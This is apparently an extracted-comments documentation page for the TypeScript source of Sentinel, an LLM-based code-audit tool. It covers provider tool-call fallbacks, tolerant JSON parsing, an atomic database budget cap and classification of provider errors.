 *    retried: asking differently cannot fix a wrong API key.
 *
 *  SCALE (5k users)
 *    Every call is cold, resending the full ~5 KB system prompt. Two changes
 *    cut cost hard at volume: prompt caching (~90% off the repeated prefix)
 *    and dedup by content hash, so the same file audited twice is served from
 *    a store rather than re-billed.
 *
 *  EDIT THIS FILE WHEN
 *    - you add a provider (add a toolCall + jsonMode pair and a dispatch arm)
 *    - the report schema changes (that lives in src/constants.ts)
 */
```

**Line 63** 

```
/**
   * What the pipeline did to produce this report (6.10).
   *
   * Optional because the two low-level call helpers below build an outcome
   * before any detector has run, and only runAudit is in a position to fill
   * it in. A caller with no database can ignore it entirely.
   */
```

**Line 71** 

```
/**
   * Which request shape produced this report. "json" means forced function
   * calling was rejected and the fallback carried the audit - a working result
   * on a degraded path, which the operator should be able to see.
   */
```

**Line 79** 

```
// The schema is restated in the prompt for the JSON fallback, since that path
```

**Line 80** 

```
// has no tool definition to carry it.
```

**Line 89** 

```
// ---------------------------------------------------------------------------
```

**Line 90** 

```
// 6.5.1  Shared helpers
```

**Line 91** 

```
// ---------------------------------------------------------------------------
```

**Line 92** 

```
/**
 * A report cut off at the token ceiling leaves truncated JSON, so parsing it
 * fails with a SyntaxError that says nothing about the real cause. Name the
 * actual problem instead - it is a settings issue, not a bug.
 */
```

**Line 104** 

```
/**
 * Models whose reasoning mode has to be switched OFF to force a tool call.
 *
 *  THE FAILURE, FROM A REAL doctor RUN AGAINST deepseek-v4-flash. The last
 *  three words are the entire diagnosis and were misread the first time:
 *
 *    <400> InternalError.Algo.InvalidParameter: The tool_choice parameter
 *    does not support being set to required or object IN THINKING MODE
 *
 *  THAT IS NOT "THIS MODEL HAS NO TOOLS". It is two features that cannot be
 *  combined: the model has tools, thinking mode is on by default, and the
 *  gateway will not accept a forced tool_choice beside it. Nothing here was
 *  sending enable_thinking at all, so the vendor's default settled a
 *  conflict nobody had noticed was a conflict.
 *
 *  This file previously answered by giving up - deepseek skipped the tool
 *  path entirely and went straight to JSON mode. That stopped paying for a
 *  call guaranteed to fail, which was worth doing, but it surrendered the
 *  provider-enforced schema, and the measured price of that was 5 of 100
 *  files returning output that would not parse.
 *
 *  `npm run probe` asked the provider directly rather than guessing:
 *
 *    forced tool call                  400, thinking mode conflict
 *    forced tool call, thinking off    OK
 *    optional tool call                OK
 *
 *  So the schema is recoverable, for one extra request parameter.
 *
 *  WHY A LIST AND NOT A PROBE AT RUNTIME.
 *    Learning it per process means one wasted call each time, and a cache
 *    that is wrong after a vendor changes something. A named list is
 *    explicit, costs nothing, and is checkable against the vendor's docs -
 *    the same argument as the issuer patterns in 3.9. `npm run probe` is
 *    how the list gets checked, deliberately by hand.
 *
 *  ADD TO THIS when a model rejects tool_choice while reasoning. The symptom
 *  is a warning about retrying in JSON mode on EVERY audit rather than
 *  occasionally. Run `npm run probe` before adding anything: if thinking-off
 *  does not fix it, the model belongs in NO_FORCED_TOOL_CALL instead.
 */
```

**Line 151** 

```
/**
 * Models that refuse a forced tool call NO MATTER WHAT, so the first attempt
 * is wasted and is skipped.
 *
 *  The escape hatch is the point: a model may reject tool_choice for a reason
 *  that switching reasoning off does not fix. `npm run probe` distinguishes the
 *  two cases - if no forced shape passes, the model goes here.
 *
 *  qwen2.5-coder:* is served locally by Ollama, whose OpenAI-compatible layer
 *  ACCEPTS tool_choice but does not HONOUR it: the small coder models answer in
 *  prose and never emit the tool call. `npm run probe` against qwen2.5-coder:1.5b
 *  measured this directly - all three tool-call shapes came back "accepted, but
 *  answered in prose", and only JSON mode passed - so forcing a tool call only
 *  wastes the first request before the fallback runs. The pattern matches the
 *  Ollama tag family (qwen2.5-coder:1.5b, :3b, :7b, :14b) - the colon in the
 *  tag is what separates it from the cloud qwen-* namespace.
 *
 *  qwen-max is here for a DIFFERENT failure, on the cloud side. The DashScope
 *  International (Singapore) compatible-mode gateway ACCEPTS the forced call for
 *  qwen-max but returns a tool-call argument string that is valid JSON followed
 *  by trailing content (a second object, or commentary), so the parser trips on
 *  EVERY audit with "Unexpected non-whitespace character after JSON" and falls
 *  back to JSON mode anyway. `npm run doctor` and a full `npm run evaluate
 *  --model` on qwen-max both showed the forced call never producing a usable
 *  report, so skipping it removes a wasted paid request and the warning spam it
 *  printed on every file. qwen-flash and qwen-plus are NOT listed - they have
 *  not shown the same; add them here (confirm with `npm run probe`) if they do.
 */
```

**Line 185** 

```
/** Signal that the request SHAPE was refused, so the fallback should run. */
```

**Line 187** 

```
/**
 * Did this JSON stop in the middle rather than being malformed all through?
 *
 *  Counts brackets outside of string literals. An object that opens and never
 *  closes was cut off; one that closes and then has trailing rubbish is a
 *  different problem and is deliberately NOT reported as truncation, because
 *  telling somebody to raise a token limit that is not the cause wastes their
 *  time and their money.
 *
 *  Escapes matter: a quote inside a string must not be read as the end of it,
 *  or a report containing code with quotes in it looks unbalanced.
 */
```

**Line 225** 

```
// Still inside a string, or still nested, means the text ran out early.
```

**Line 235** 

```
// Marks this as OUR parser's complaint rather than the provider's, so
```

**Line 236** 

```
// classifyAuditError can tell them apart without reading the wording. See
```

**Line 237** 

```
// the note on the flag in 06-ai/errors.ts for what breaking that cost.
```

**Line 242** 

```
/**
 * Escape the raw control characters a model leaves inside JSON strings.
 *
 *  WHY THIS IS THE COMMON FAILURE AND NOT AN EDGE CASE
 *    JSON forbids an unescaped character below 0x20 inside a string. A
 *    literal newline has to be written \n. Models know this and mostly do it
 *    - until they are quoting somebody's source code, at which point they
 *    paste the lines as they found them, newlines and all.
 *
 *    Every finding this tool produces carries an affectedCode field. QUOTING
 *    MULTI-LINE CODE IS THE ENTIRE JOB, so the one thing most likely to
 *    break the JSON is the thing the schema asks for on every finding.
 *
 *  WHY REPAIRING IS SAFE HERE, WHEN REPAIRING JSON USUALLY IS NOT
 *    This only rewrites bytes that are ILLEGAL WHERE THEY APPEAR. A raw
 *    newline inside a string literal cannot be valid JSON under any reading,
 *    so replacing it with \n cannot change the meaning of a document that
 *    would otherwise have parsed. Nothing outside a string is touched, and a
 *    document that already parses never reaches this function.
 */
```

**Line 298** 

```
/**
 * Models asked for raw JSON still sometimes wrap it in a fence or add a
 * sentence around it. Take the outermost object rather than failing on it.
 */
```

**Line 307** 

```
// shapeError, NOT a plain Error, AND THE JSON PATH GOT THIS WRONG TOO.
```

**Line 308** 

```
//
```

**Line 309** 

```
//   The tool path was fixed to throw shapeError. This one was left
```

**Line 310** 

```
//   throwing plain Errors, so when the FALLBACK failed, a production log
```

**Line 311** 

```
//   read:
```

**Line 312** 

```
//
```

**Line 313** 

```
//     [unknown] The audit call failed.
```

**Line 314** 

```
//       (provider said: "Model returned a malformed report.")
```

**Line 315** 

```
//
```

**Line 316** 

```
//   Wrong twice in one line. The provider never said that - Sentinel did,
```

**Line 317** 

```
//   about the provider - and 'unknown' is the classification for an error
```

**Line 318** 

```
//   nobody recognised, when this is the most recognised failure in the
```

**Line 319** 

```
//   file. errors.ts carries a comment warning about precisely this
```

**Line 320** 

```
//   misattribution; only half of it had been fixed.
```

**Line 329** 

```
// ONE MORE ATTEMPT, at the single most likely cause. See above for why
```

**Line 330** 

```
// this repair cannot turn a valid document into a different one.
```

**Line 334** 

```
// KEEP THE PARSER'S OWN WORDS. This catch used to be bare `catch {}`,
```

**Line 335** 

```
// which threw away the only precise information anybody had.
```

**Line 336** 

```
//
```

**Line 337** 

```
//   "Model returned a malformed report" was true and led nowhere. It
```

**Line 338** 

```
//   sent a real debugging session after truncation, and after a token
```

**Line 339** 

```
//   ceiling that was raised from 16k to 24k for nothing, because the
```

**Line 340** 

```
//   message described the SYMPTOM and V8 had already described the
```

**Line 341** 

```
//   CAUSE - down to the character position.
```

**Line 342** 

```
//
```

**Line 343** 

```
//   The parser's message names the fault and its position and contains
```

**Line 344** 

```
//   none of the document, so it is safe to print: a report can quote a
```

**Line 345** 

```
//   credential out of somebody's source, and this never quotes the
```

**Line 346** 

```
//   report.
```

**Line 356** 

```
// ---------------------------------------------------------------------------
```

**Line 357** 

```
// 6.5.2  Entry point - dispatch, then fall back if the shape was refused
```

**Line 358** 

```
// ---------------------------------------------------------------------------
```

**Line 363** 

```
/**
   * The file this payload came from, when the caller knows it.
   *
   * Optional because most callers do not: a pasted snippet has no filename.
   * It is worth threading through anyway, because the dependency scan is
   * triggered BY the name - package-lock.json and requirements.txt are
   * recognised as lockfiles, and a lockfile pasted without its name is just
   * a large JSON document.
   */
```

**Line 377** 

```
// THE RULE PACK GOES IN THE SYSTEM INSTRUCTION, NOT THE USER MESSAGE.
```

**Line 378** 

```
//   It is the same text on every call for a given language, so it belongs
```

**Line 379** 

```
//   in the stable prefix where prompt caching can absorb it. Putting it
```

**Line 380** 

```
//   beside the payload would make the prefix differ on every request and
```

**Line 381** 

```
//   pay full price for the repetition every time.
```

**Line 382** 

```
//
```

**Line 383** 

```
//   6.9 explains why the whole pack is sent rather than retrieved: at
```

**Line 384** 

```
//   roughly 2,450 tokens it is 2.4% of a 100k context, and retrieval that
```

**Line 385** 

```
//   misses a rule loses a finding silently.
```

**Line 388** 

```
// WHICH RULES, RECORDED BEFORE THE CALL THAT USES THEM.
```

**Line 389** 

```
//
```

**Line 390** 

```
//   The pack is selected deterministically from the file extension, so it
```

**Line 391** 

```
//   is reproducible in principle - but only if you still have the corpus
```

**Line 392** 

```
//   that was in force at the time. rules/corpus.json is edited; a report
```

**Line 393** 

```
//   from three months ago was produced under a pack that no longer exists,
```

**Line 394** 

```
//   and nothing recorded which one.
```

**Line 416** 

```
// A model that cannot accept a forced tool call goes straight to JSON
```

**Line 417** 

```
// mode. Attempting it anyway would work - the fallback below catches it -
```

**Line 418** 

```
// and would double the cost of every audit to learn something already
```

**Line 419** 

```
// known.
```

**Line 420** 

```
//
```

**Line 421** 

```
// ONE CALL, and the first draft of this made two: it awaited jsonMode
```

**Line 422** 

```
// twice, once for the outcome and once inside the merge. That would have
```

**Line 423** 

```
// doubled the cost this branch exists to halve, which is the kind of
```

**Line 424** 

```
// mistake that hides behind a correct-looking result.
```

**Line 433** 

```
// "rejected" WAS THE WRONG WORD AND SENT THE READER TO THE WRONG PLACE.
```

**Line 434** 

```
//
```

**Line 435** 

```
//   This branch catches every recoverable failure, but the text named
```

**Line 436** 

```
//   only one of them. In production it printed
```

**Line 437** 

```
//
```

**Line 438** 

```
//     deepseek-v4-pro rejected the forced tool call; retrying in JSON
```

**Line 439** 

```
//     mode. Sentinel could not read the response: Model returned a
```

**Line 440** 

```
//     malformed report.
```

**Line 441** 

```
//
```

**Line 442** 

```
//   and those two halves contradict each other. A rejected call returns
```

**Line 443** 

```
//   no report to be malformed. What actually happened was the opposite:
```

**Line 444** 

```
//   the provider ACCEPTED the forced call and the report came back
```

**Line 445** 

```
//   unreadable - which, given the enable_thinking fix, is now the
```

**Line 446** 

```
//   likelier of the two and was the one the message did not describe.
```

**Line 447** 

```
//
```

**Line 448** 

```
//   The detail after the semicolon was right all along. The prefix was
```

**Line 449** 

```
//   overwriting it with a guess.
```

**Line 458** 

```
// Deterministic detectors run alongside the model, not instead of it.
```

**Line 459** 

```
// Neither can do the other's job: the model cannot know what advisories
```

**Line 460** 

```
// were published this week, and no pattern can reason about whether a
```

**Line 461** 

```
// value reaching a query is attacker-controlled.
```

**Line 462** 

```
// THE MODEL'S OWN STEP. Its errors are handled above and do not reach
```

**Line 463** 

```
// here, so by this point it has produced a report one way or the other -
```

**Line 464** 

```
// and WHICH way is worth recording, because the JSON fallback is a weaker
```

**Line 465** 

```
// guarantee than the forced schema and the operator should be able to see
```

**Line 466** 

```
// that a run took it.
```

**Line 485** 

```
// THE FOUR OUTCOMES THIS TABLE EXISTS TO TELL APART.
```

**Line 486** 

```
//   No source label means no way to know whether this is a lockfile, so
```

**Line 487** 

```
//   the scan does not apply rather than being switched off. Both produce
```

**Line 488** 

```
//   zero findings and they are not the same fact.
```

**Line 511** 

```
// THE MERGE IS A STEP TOO, and the count it records is the one that cannot
```

**Line 512** 

```
// be recovered afterwards: how many model findings were dropped for
```

**Line 513** 

```
// duplicating a deterministic one. That overlap is precisely what phase 11
```

**Line 514** 

```
// wants to reason about (docs/CORROBORATION.md), and without this row it
```

**Line 515** 

```
// is gone the moment the report is written.
```

**Line 533** 

```
/**
 * Merge the deterministic findings into the model's report.
 *
 * WHY HERE, AND NOT IN THE ROUTE
 *   Four callers reach runAudit: the audit route, the queue worker, the
 *   batch endpoint and the GitHub webhook. Merging in the route would give
 *   secret detection to one of them, and the other three would silently lack
 *   it - a gap nobody would notice until a webhook missed a committed key.
 *   One place, every caller.
 *
 * WHY THE SCAN READS THE WHOLE PAYLOAD
 *   The model receives a truncated excerpt when a file is large. This does
 *   not: it costs nothing to read every byte, so a key on line 4000 is found
 *   even though the model never saw it.
 *
 * ON DUPLICATES
 *   The model finds some of these too, and its version is an opinion with
 *   the secret quoted in full. The deterministic version supersedes it: same
 *   credential, higher confidence, redacted value. Dropping the model's
 *   overlapping finding stops the same key appearing twice at two
 *   confidences, which would leave a reader unsure whether it is one problem
 *   or two.
 */
```

**Line 562** 

```
// The model's own secret findings, identified by it having quoted the
```

**Line 563** 

```
// credential this scanner already found. Comparing on the raw value works
```

**Line 564** 

```
// because the scanner redacts and the model does not.
```

**Line 578** 

```
// A payload with a committed credential is not secure, whatever the
```

**Line 579** 

```
// model concluded about the rest of it. Leaving isSecure true beside a
```

**Line 580** 

```
// Critical finding would be the single most misleading thing this system
```

**Line 581** 

```
// could render.
```

**Line 584** 

```
// Secrets first: they are Critical, certain, and the only findings here
```

**Line 585** 

```
// that are live until somebody acts on them.
```

**Line 590** 

```
// ---------------------------------------------------------------------------
```

**Line 591** 

```
// 6.5.3  Qwen (OpenAI-compatible wire format)
```

**Line 592** 

```
// ---------------------------------------------------------------------------
```

**Line 616** 

```
// Not "you may use this tool" - "you MUST".
```

**Line 619** 

```
// THE PARAMETER THAT BUYS BACK THE SCHEMA.
```

**Line 620** 

```
//
```

**Line 621** 

```
//   deepseek-v4 runs with reasoning on by default, and this gateway
```

**Line 622** 

```
//   refuses a forced tool_choice beside it. Switching reasoning off is
```

**Line 623** 

```
//   what makes the two compatible; see NEEDS_THINKING_DISABLED above for
```

**Line 624** 

```
//   the error that says so and the probe that confirmed it.
```

**Line 625** 

```
//
```

**Line 626** 

```
//   Spread rather than set unconditionally, because it is a DashScope
```

**Line 627** 

```
//   extension to the OpenAI-compatible body. Sending it to a provider
```

**Line 628** 

```
//   that has never heard of it is a good way to earn a 400 from a model
```

**Line 629** 

```
//   that was working fine, so it goes only to the models that need it.
```

**Line 637** 

```
// Some gateways accept the tool definition and then answer in prose anyway.
```

**Line 638** 

```
// Treat that as a refused shape so the fallback picks it up, rather than
```

**Line 639** 

```
// failing an audit the model was perfectly able to perform.
```

**Line 645** 

```
// parseJsonReport, NOT JSON.parse, AND THIS COSTS REAL MONEY.
```

**Line 646** 

```
//
```

**Line 647** 

```
//   The JSON-mode fallback below has always parsed tolerantly: it strips
```

**Line 648** 

```
//   a code fence, ignores prose around the object, and takes the
```

**Line 649** 

```
//   outermost {...}. This path used bare JSON.parse. Same content, two
```

**Line 650** 

```
//   parsers, one of them strict for no reason.
```

**Line 651** 

```
//
```

**Line 652** 

```
//   So whenever qwen-plus wrapped its tool arguments in a fence or added
```

**Line 653** 

```
//   a sentence, the tool call "failed" and the fallback then parsed the
```

**Line 654** 

```
//   very same text successfully. On a real 100-file evaluation that
```

**Line 655** 

```
//   fired on roughly every other file, and every fallback is a SECOND
```

**Line 656** 

```
//   BILLED CALL - about 1.5x the cost of the run, for nothing.
```

**Line 657** 

```
//
```

**Line 658** 

```
//   Some gateways also hand back `arguments` already decoded rather than
```

**Line 659** 

```
//   as a string, which JSON.parse turns into "[object Object]".
```

**Line 666** 

```
// shapeError, NOT a plain Error, and the difference is the whole audit.
```

**Line 667** 

```
//
```

**Line 668** 

```
//   A few lines up, "the model returned no tool call" throws shapeError
```

**Line 669** 

```
//   and is retried in JSON mode. This threw a plain Error with no
```

**Line 670** 

```
//   status, which classifies as 'unknown', is not in RECOVERABLE, and
```

**Line 671** 

```
//   propagates all the way out - so the identical class of failure was
```

**Line 672** 

```
//   recovered in one branch and fatal in the other.
```

**Line 673** 

```
//
```

**Line 674** 

```
//   Both mean the same thing: the model produced the wrong SHAPE, which
```

**Line 675** 

```
//   is exactly what the JSON-mode fallback was built for. The model
```

**Line 676** 

```
//   usually gets it right on the retry.
```

**Line 677** 

```
//
```

**Line 678** 

```
//   Found by a real evaluation run against qwen-plus, which died on the
```

**Line 679** 

```
//   sixth file of twenty-five and reported nothing - after the first
```

**Line 680** 

```
//   five had already been paid for.
```

**Line 681** 

```
// TRUNCATION AND GIBBERISH ARE THE SAME MESSAGE, AND THEY NEED
```

**Line 682** 

```
// DIFFERENT ACTIONS.
```

**Line 683** 

```
//
```

**Line 684** 

```
//   Seen in production on a 49KB payload routed to deepseek-v4-pro: the
```

**Line 685** 

```
//   tool call was accepted, the arguments came back cut off mid-object,
```

**Line 686** 

```
//   and the log said "Model returned a malformed report" - which reads
```

**Line 687** 

```
//   as the model producing nonsense. The fix for nonsense is to retry
```

**Line 688** 

```
//   or change model. The fix for a truncated report is to raise
```

**Line 689** 

```
//   AUDIT_MAX_TOKENS, and nothing in that message pointed there.
```

**Line 690** 

```
//
```

**Line 691** 

```
//   finish_reason above catches the honest case, but a gateway that sets
```

**Line 692** 

```
//   finish_reason to "tool_calls" while still cutting the arguments
```

**Line 693** 

```
//   short slips past it. So the text itself is inspected: JSON that
```

**Line 694** 

```
//   opens an object and never closes it did not get finished.
```

**Line 695** 

```
//
```

**Line 696** 

```
//   The fallback still runs either way - this only changes what the
```

**Line 697** 

```
//   operator is told, which is the whole difference between a fixable
```

**Line 698** 

```
//   problem and a mysterious one.
```

**Line 707** 

```
// AND CARRY THE REASON OUT WITH IT.
```

**Line 708** 

```
//
```

**Line 709** 

```
//   This threw a fixed string, so parseJsonReport's diagnosis - which
```

**Line 710** 

```
//   names the fault and its character position - was produced and then
```

**Line 711** 

```
//   discarded one frame later. The operator saw "malformed report" and
```

**Line 712** 

```
//   had nothing to act on, which is how a token ceiling ended up being
```

**Line 713** 

```
//   raised twice for a fault that had nothing to do with tokens.
```

**Line 759** 

```
// ---------------------------------------------------------------------------
```

**Line 760** 

```
// 6.5.4  Anthropic
```

**Line 761** 

```
// ---------------------------------------------------------------------------
```

## src/server/06-ai/budget-store.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  6.3  THE DURABLE BUDGET - hold, charge, release
 * ===========================================================================
 *
 *  RESUME(multi-tenant-ledger) PARKED
 *    The ceiling here is ONE ceiling, for the operator who owns the API key.
 *    With more than one tenant that becomes a question this file cannot
 *    answer on its own: does each tenant bring a key, or does the operator
 *    pay and meter them separately? The first needs key storage per tenant;
 *    the second needs a per-tenant window beside the global one, and the
 *    hold/charge pair has to respect both or a tenant can spend the whole
 *    month.
 *
 *    Paired with RESUME(multi-tenant-identity) in 2.6. Neither is worth
 *    doing without the other.
 *
 *  THE BUG THIS FILE EXISTS TO CLOSE
 *    The in-memory governor (6.2) does three things in a row:
 *
 *        1. read how much has been spent
 *        2. decide whether this audit fits under the cap
 *        3. spend
 *
 *    Two requests a millisecond apart both finish step 1 before either
 *    reaches step 3. Both read the same number, both pass step 2, both spend.
 *    Neither did anything wrong alone; the problem is that they overlapped.
 *
 *    Measured on a real database, twenty simultaneous claims of $0.10 against
 *    a $1.00 ceiling took it to $2.00 - twice the cap that was promised. The
 *    proof is db/verify/budget-race.sh, which runs both versions.
 *
 *  THE FIX IS A WHERE CLAUSE, NOT AN IF STATEMENT
 *    The check and the spend are the same UPDATE. PostgreSQL locks the row,
 *    so a second request WAITS and then re-evaluates against the updated
 *    total rather than a stale one. No room left means the UPDATE matches
 *    zero rows, and "zero rows updated" is the refusal.
 *
 *    No application if-statement is ever given the chance to make that
 *    decision, which means none of them can get it wrong.
 *
 *  HOLD, THEN CHARGE - AND WHY
 *    Admission is decided on the maximum a call COULD cost, never on what it
 *    probably will. So the worst case is HELD before the call and the real
 *    figure CHARGED after it, with the difference released.
 *
 *    A petrol pump does exactly this: it holds an amount on the card before
 *    you pump, because it cannot know what you will take, then settles the
 *    real figure and releases the rest.
 *
 *    Between hold and charge the budget looks more spent than it is. That is
 *    the safe direction. Wrong the other way means breaking a promised cap.
 *
 *  THIS ONE FAILS CLOSED, UNLIKE THE THROTTLE
 *    A database failure here REFUSES the audit.
 *
 *    3.1 and 4.3 deliberately fail open, because refusing every request over
 *    a storage blip turns a small problem into a total outage. The harm there
 *    is extra load. The harm HERE is real money on a real card, and the cap
 *    is a promise rather than a preference - so when the system cannot tell
 *    whether there is budget, the answer is no.
 *
 *    The same reasoning, applied to different stakes, gives opposite answers.
 *    Noticing that is the point.
 *
 *  EDIT THIS FILE WHEN
 *    - a new budget scope is needed
 *    - the hold/charge lifecycle changes
 */
```

**Line 78** 

```
/** A claim on the budget. Must be settled or released - never abandoned. */
```

**Line 85** 

```
/** The period label for a scope, right now. */
```

**Line 95** 

```
/**
 * Make sure the window for right now exists.
 *
 * WHY THIS IS HOW PERIODS ROLL OVER
 *   There is no scheduled job that opens next month's window. The first
 *   request of a new period creates it, so a rollover cannot be missed
 *   because a cron did not fire or a server was asleep at midnight.
 *
 *   That matters more than it sounds. holdSpend below is an UPDATE, and an
 *   UPDATE that matches no row reports zero rows changed - which is exactly
 *   the signal for REFUSED. So a missing window would not crash; it would
 *   silently refuse every audit, and the service would look broken with
 *   nothing in the logs explaining why.
 *
 * ON CONFLICT DO NOTHING, never DO UPDATE: an operator who raised a ceiling
 * by hand must not have it quietly reset by the next request.
 */
```

**Line 121** 

```
/**
 * Claim `amountUsd` against a scope. Returns a hold, or null if refused.
 *
 * The whole decision is the WHERE clause of one UPDATE. See the header.
 */
```

**Line 143** 

```
// Zero rows is the refusal. There was no room, and nothing was taken.
```

**Line 158** 

```
/**
 * The call finished. Replace the hold with what it actually cost.
 *
 * WHY THIS DOES NOT REFUSE WHEN THE ACTUAL COST EXCEEDS THE HOLD
 *   The money is already spent - the provider has billed it. Refusing here
 *   would be refusing to write down a fact. If an actual regularly exceeds
 *   its worst case, the estimator is wrong and that is what needs fixing;
 *   the ledger's job is to record what happened, not to argue with it.
 */
```

**Line 181** 

```
// greatest(0, ...) above is not defensive noise. ck_spend_window_held
```

**Line 182** 

```
// refuses a negative held total, so a double-charge would otherwise throw
```

**Line 183** 

```
// AFTER the provider has already been paid - turning a bookkeeping slip
```

**Line 184** 

```
// into a failed request for work that succeeded.
```

**Line 195** 

```
/**
 * The call failed. Give the held money back.
 *
 * Never skip this on an error path. A hold that is never released is money
 * the budget believes is spent for ever, and the ceiling quietly falls every
 * time a provider times out.
 */
```

**Line 218** 

```
/** What is left in a scope right now. Advisory - holdSpend is the authority. */
```

**Line 231** 

```
/**
 * WHY remainingUsd IS ONLY ADVISORY
 *   Between reading it and acting on it, someone else may have taken the
 *   money. That gap is precisely the race this file exists to close, so no
 *   admission decision may be made from this number - it is for reporting.
 *
 *   holdSpend is the only function permitted to decide, because it is the
 *   only one where the check and the claim are the same statement.
 */
```

## src/server/06-ai/budget.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.2  BUDGETS - spend tracking, and the governor that enforces the cap
 * ===========================================================================
 *
 *  TWO BUDGETS, TWO PURPOSES
 *    Daily   (PUBLIC_DAILY_BUDGET_USD)  caps what anonymous visitors can cost.
 *    Monthly (MONTHLY_BUDGET_USD)       caps everything, demo and operator
 *                                        alike - it is one API bill.
 *
 *  THE GOVERNOR
 *    The ladder (6.1) answers "which model suits this payload". It cannot
 *    answer "can I still afford that model in week three of the month", and
 *    that second question is the one that actually keeps a hard cap.
 *
 *    Policy, in order:
 *      1. Take the ladder's choice for this payload.
 *      2. If its WORST CASE does not fit the remaining budget, step DOWN the
 *         ladder - a cheaper model producing a report beats no report.
 *      3. If even the cheapest tier does not fit, refuse. Only here does work
 *         actually stop.
 *
 *  WORST-CASE ADMISSION - the property that makes the cap hold
 *    Admission is decided on the maximum a call COULD cost (full payload in,
 *    full-length report out), never on what it probably will. Being wrong low
 *    means overshooting a cap you promised to hold; being wrong high only
 *    means being slightly conservative.
 *
 *  THE HONEST MEASUREMENT
 *    Audits per $10 month on 50 KB files:  401 without the governor, 402 with.
 *    A 0% throughput gain. With two closely-priced Qwen tiers the downgrade
 *    only fires in the last fractions of a dollar. It is documented as
 *    INSURANCE, not an optimisation - it earns its keep when the price spread
 *    is wide (restore Opus and it stops one call eating a fifth of the month).
 *
 *  THE SCALE NOTE THIS FILE USED TO CARRY, NOW ACTED ON
 *    "Both counters live in THIS process's memory, so they are per-instance
 *     and reset on deploy - meaning N instances can spend N times the cap."
 *
 *    With DATABASE_URL set, admission goes through acquireBudget() below,
 *    which claims money with the single atomic statement in 6.3. The counters
 *    here remain as the no-database fallback.
 *
 *    It was worse than the note said. The cap was breakable by ONE instance:
 *    read-then-write let simultaneous requests all read the same total and
 *    all decide they fitted. Twenty claims of $0.10 against a $1.00 ceiling
 *    reached $2.00. See db/verify/budget-race.sh.
 *
 *  EDIT THIS FILE WHEN
 *    - you move spend tracking to a shared store
 *    - (to change the budgets themselves, edit 1.2)
 */
```

**Line 73** 

```
// ---------------------------------------------------------------------------
```

**Line 74** 

```
// 6.2.1  Daily budget - anonymous demo traffic
```

**Line 75** 

```
// ---------------------------------------------------------------------------
```

**Line 78** 

```
/** Remaining daily budget. Rolls the day over as a side effect. */
```

**Line 90** 

```
/**
 * Worst case for one demo request: the whole payload in, plus a full-length
 * report out. Shares its arithmetic with the UI's preview (src/lib/estimate)
 * so the estimate a user is shown matches the limit enforced here.
 */
```

**Line 105** 

```
// roll the day over before adding
```

**Line 110** 

```
// ---------------------------------------------------------------------------
```

**Line 111** 

```
// 6.2.2  Monthly budget - everything
```

**Line 112** 

```
// ---------------------------------------------------------------------------
```

**Line 116** 

```
// YYYY-MM
```

**Line 135** 

```
// roll the month over before adding
```

**Line 140** 

```
// ---------------------------------------------------------------------------
```

**Line 141** 

```
// 6.2.3  The governor
```

**Line 142** 

```
// ---------------------------------------------------------------------------
```

**Line 144** 

```
/** null means refuse - nothing on the ladder is affordable. */
```

**Line 151** 

```
/**
 * Choose the best model the remaining monthly budget can afford.
 *
 * Runs in O(k) over the k ladder tiers (k = 2 here), independent of payload
 * size - it is arithmetic on a token estimate, not a scan of the payload.
 */
```

**Line 162** 

```
// Step DOWN from the ladder's preference, never up.
```

**Line 183** 

```
// ---------------------------------------------------------------------------
```

**Line 184** 

```
// 6.2.4  Durable admission
```

**Line 185** 

```
// ---------------------------------------------------------------------------
```

**Line 187** 

```
/** A granted claim: which model, and the hold that must be settled. */
```

**Line 195** 

```
/**
 * Pick a model AND claim the money for it, atomically.
 *
 * WHY THE LADDER IS WALKED AGAIN HERE INSTEAD OF TRUSTING governBudget
 *   governBudget reads the remaining budget and then chooses. Between those
 *   two moments another request may have taken the money - which is the exact
 *   race this whole change exists to close, so its answer is a PREFERENCE,
 *   not a decision.
 *
 *   holdSpend is the authority. If a hold fails, the money went to someone
 *   else in the meantime, so this steps DOWN the ladder and tries again with
 *   a cheaper model. A cheaper report beats no report; that was already the
 *   governor's policy, and this makes it true under concurrency rather than
 *   only when nobody else is asking.
 *
 *   This is optimistic concurrency: assume it will work, detect that it did
 *   not, retry with less. No locks held across the model choice, and no
 *   possibility of two requests both being told yes.
 *
 * WHY PUBLIC REQUESTS TAKE TWO HOLDS
 *   A demo visitor spends against both the daily public budget and the
 *   overall monthly one. Both must be claimed, and if the second fails the
 *   first is RELEASED before refusing - otherwise a refused request would
 *   quietly consume daily budget it never used.
 */
```

**Line 234** 

```
// too expensive right now - try a cheaper tier
```

**Line 240** 

```
// Give back what we already took. A refusal must cost nothing.
```

**Line 255** 

```
// even the cheapest tier does not fit
```

**Line 258** 

```
/** Settle every hold from an acquisition with what the call actually cost. */
```

**Line 276** 

```
/** Return every hold. For the path where the call failed and cost nothing. */
```

## src/server/06-ai/errors.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.3  ERROR CLASSIFICATION - turn a shrug into an instruction
 * ===========================================================================
 *
 *  THE DEFECT THIS FIXES
 *    Every provider failure used to reach the user as:
 *
 *        "An internal error occurred during the audit."
 *
 *    A rejected key, a wrong region, an unknown model, a content-filter
 *    refusal, exhausted quota and a truncated report all looked identical.
 *    The only way to tell them apart was to read server logs.
 *
 *    That is not a small annoyance - it IS the bug. A failure you cannot see
 *    is unfixable no matter how simple its cause.
 *
 *  THE OTHER JOB THIS DOES
 *    It decides what may be RETRIED. Only "request" is recoverable, because
 *    only a rejected request SHAPE can be fixed by asking differently. A wrong
 *    API key will be just as wrong on the second attempt.
 *
 *  WHO SEES THE DETAIL
 *    Signed-in operators only. Anonymous demo visitors still get the generic
 *    message: they can change none of these settings, and the provider's
 *    wording is operating detail a public demo should not publish.
 *
 *  EDIT THIS FILE WHEN
 *    - a provider starts returning an error shape that lands in "unknown"
 */
```

**Line 43** 

```
/**
 * Kinds worth retrying on a different request shape.
 * Everything else is a fact about the account, the model, or the network.
 */
```

**Line 53** 

```
/**
 * The provider's own wording.
 * The OpenAI SDK keeps it on err.error.message and puts a generic string on
 * err.message, so prefer the former.
 */
```

**Line 74** 

```
// OUR OWN PARSER'S FAILURES, IDENTIFIED BY A FLAG RATHER THAN BY WORDING.
```

**Line 75** 

```
//
```

**Line 76** 

```
//   This used to be `/^Model returned /.test(detail)` further down, which
```

**Line 77** 

```
//   worked only for as long as nobody changed the wording of a message.
```

**Line 78** 

```
//   Somebody did: a new shapeError beginning "Model's report was cut off"
```

**Line 79** 

```
